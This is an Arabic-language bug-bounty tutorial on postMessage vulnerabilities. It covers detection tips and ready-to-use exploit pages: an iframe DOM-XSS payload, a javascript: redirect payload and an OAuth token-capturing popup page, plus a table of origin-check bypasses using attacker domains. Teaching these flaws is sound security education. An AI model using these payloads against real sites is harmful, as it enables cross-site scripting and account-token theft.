> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[08-client-side-vulnerabilities/README|💻 ثغرات جانب العميل]] / [[08-client-side-vulnerabilities/04-postmessage-and-dom/README|📁 04-postmessage-and-dom]] / [[08-client-side-vulnerabilities/04-postmessage-and-dom/postmessage-vulnerabilities|📨 ثغرات PostMessage]]

---

# 📨 استغلال ثغرات التخاطب بين النوافذ (`window.postMessage` Vulnerabilities)

> **المرحلة**: 08.4 | **الخطورة**: High | **متوسط المكافأة**: \$1,500 - \$6,000

---

## 📌 1. تعريف الثغرة وآلية عملها التقنية (Definition & Mechanism)

تمنح سياسة نفس المصدر (Same-Origin Policy) حماية قوية تمنع موقعاً خارجياً (`evil.com`) من التفاعل مع صفحة الموقع الهدف (`target.com`).  
لتجاوز هذا القيد بشكل رسمي بين النوافذ المنبثقة (Popups) وإطارات الـ `<iframe>` (مثل نوافذ تسجيل الدخول عبر OAuth، بوابات الدفع، أو الشات)، تستخدم المتصفحات دالة JavaScript تسمى **`window.postMessage()`**.

تقع الثغرة في حالتين رئيسيتين:
1. **الاستقبال غير الآمن ( leads to DOM XSS / State Manipulation)**:
   - الموقع يضع مستمعاً للرسائل `window.addEventListener("message", function(event) { ... })` لكنه **ينسى التحقق من `event.origin`** (أو يتحقق منه بطريقة خاطئة مثل `indexOf`), ثم يمرر `event.data` مباشرة إلى دالة خطيرة مثل `innerHTML` أو `eval` أو `location.href`!
2. **الإرسال غير الآمن (leads to Token / Sensitive Data Theft)**:
   - الموقع يرسل بيانات حساسة (مثل `access_token` أو `jwt`) باستخدام `targetWindow.postMessage(secretToken, "*")` حيث تعني النجمة `*` أن أي موقع يفتح هذه الصفحة يمكنه استلام التوكن السري!

---

## 🔍 2. الاستطلاع الموجه: كيف تكتشف ثغرات PostMessage من المتصفح؟

### أ) الفحص اللحظي داخل Firefox / Chrome DevTools
1. افتح الموقع الهدف واضغط `F12` (أو `Ctrl+Shift+I`).
2. انتقل إلى تبويب **Inspector / Elements** ثم اضغط على تبويب **Event Listeners** في القائمة الجانبية (أو في Firefox انظر لشارة **`event`** بجانب وسم `window` أو `<body>`).
3. ابحث عن حدث باسم **`message`**! إذا وجدته، انقر عليه ليفتح لك السطر البرمجي المسؤول عن استقبال الرسائل.

### ب) البحث في جميع ملفات الجافاسكريبت (`Ctrl + Shift + F` في DevTools)
اضغط `Ctrl + Shift + F` داخل نافذة **Debugger / Sources** في المتصفح وابحث عن الكلمات التالية:
```javascript
addEventListener("message"
addEventListener('message'
.postMessage(
onmessage
event.origin
e.origin
```

### ج) استخدام إضافة المتصفح `postMessage-tracker`
توجد إضافة شهيرة للمتصفح تسمى **postMessage-tracker** ترصد تلقائياً كل دالة `addEventListener('message')` في أي صفحة تزورها وتعرض لك الكود الخاص بها في أيقونة الإضافة فوراً!

---

## 💥 3. كيفية الاستغلال خطوة بخطوة (Step-by-Step Exploitation)

### السيناريو 1: غياب التحقق من `event.origin` المؤدي إلى DOM XSS
لنفترض أنك وجدت الكود التالي داخل ملف جافاسكريبت في الموقع الهدف (`https://target.com/dashboard`):
```javascript
window.addEventListener("message", function(e) {
    // لا يوجد تحقق من e.origin!
    document.getElementById("notification").innerHTML = e.data.msg;
});
```

#### كود الاستغلال الجاهز (HTML Exploit PoC):
أنشئ ملف `exploit.html` وافتحه في متصفحك:
```html
<!DOCTYPE html>
<html>
<head><title>PostMessage XSS PoC</title></head>
<body>
    <h3>PostMessage Exploit Running...</h3>
    <iframe id="victim" src="https://target.com/dashboard" width="800" height="500"></iframe>

    <script>
        const iframe = document.getElementById("victim");
        iframe.onload = function() {
            // إرسال الحمولة إلى نافذة الموقع الهدف بعد تحميلها
            const payload = {
                msg: "<img src=x onerror=alert(document.domain)>"
            };
            iframe.contentWindow.postMessage(payload, "*");
        };
    </script>
</body>
</html>
```

---

### السيناريو 2: استغلال `location.href` في PostMessage لتنفيذ `javascript:` XSS
كثيراً ما يستخدم المطورون `postMessage` لإعادة توجيه الصفحة بعد انتهاء عملية الدفع أو الدخول:
```javascript
window.addEventListener("message", function(e) {
    if (e.data.action === "redirect") {
        window.location.href = e.data.url; // Sink خطير جداً!
    }
});
```
#### الحمولة القاتلة:
أرسل `url: "javascript:alert(document.cookie)"`!
```javascript
iframe.contentWindow.postMessage({
    action: "redirect",
    url: "javascript:alert(document.domain)"
}, "*");
```

---

### السيناريو 3: سرقة توكنات OAuth و JWT عند استخدام `postMessage(..., "*")`
إذا كانت صفحة تسجيل الدخول المنبثقة ترسل التوكن للنافذة الأم عبر:
`window.opener.postMessage({token: "eyJhbG..."}, "*");`
يمكنك إنشاء صفحة تفتح ذلك الرابط عبر `window.open()` وتستمع للرسالة لتسرق التوكن:

```html
<!DOCTYPE html>
<html>
<body>
    <button onclick="stealToken()">Click Here to Win</button>
    <script>
        window.addEventListener("message", function(e) {
            // التقاط التوكن المرسل من نافذة الموقع الهدف
            console.log("Stolen Data:", e.data);
            alert("Stolen Token: " + JSON.stringify(e.data));
        });

        function stealToken() {
            window.open("https://target.com/oauth/authorize?client_id=123&response_type=token", "_blank");
        }
    </script>
</body>
</html>
```

---

## 🛠️ 4. طرق تجاوز فلاتر `event.origin` الخاطئة (Origin Check Bypasses)

حتى عندما يضع المبرمج شرط تحقق من `event.origin`، غالباً ما يخطئ في كتابة الشرط:

| الكود الضعيف الذي كتبه المبرمج | كيف تتجاوزه؟ (النطاق الذي تشتريه للاستغلال) |
|---|---|
| `if (e.origin.indexOf("target.com") !== -1)` | يبحث فقط عن وجود الكلمة في أي مكان! استخدم: `https://target.com.evil.com` أو `https://eviltarget.com` |
| `if (e.origin.startsWith("https://target.com"))` | يفحص البداية فقط! استخدم: `https://target.com.evil.com` |
| `if (e.origin.endsWith("target.com"))` | يفحص النهاية بدون نقطة! استخدم: `https://eviltarget.com` |
| `if (/^https:\/\/.*\.target\.com$/.test(e.origin))` | النقطة الأولى في Regex غير مهربة تقبل أي حرف! أو ابحث عن XSS في أي نطاق فرعي |
| `if (e.origin === "null")` | ضع كود الاستغلال داخل `<iframe sandbox="allow-scripts allow-top-navigation">` ليصبح الـ Origin الخاص بك هو `"null"`! |

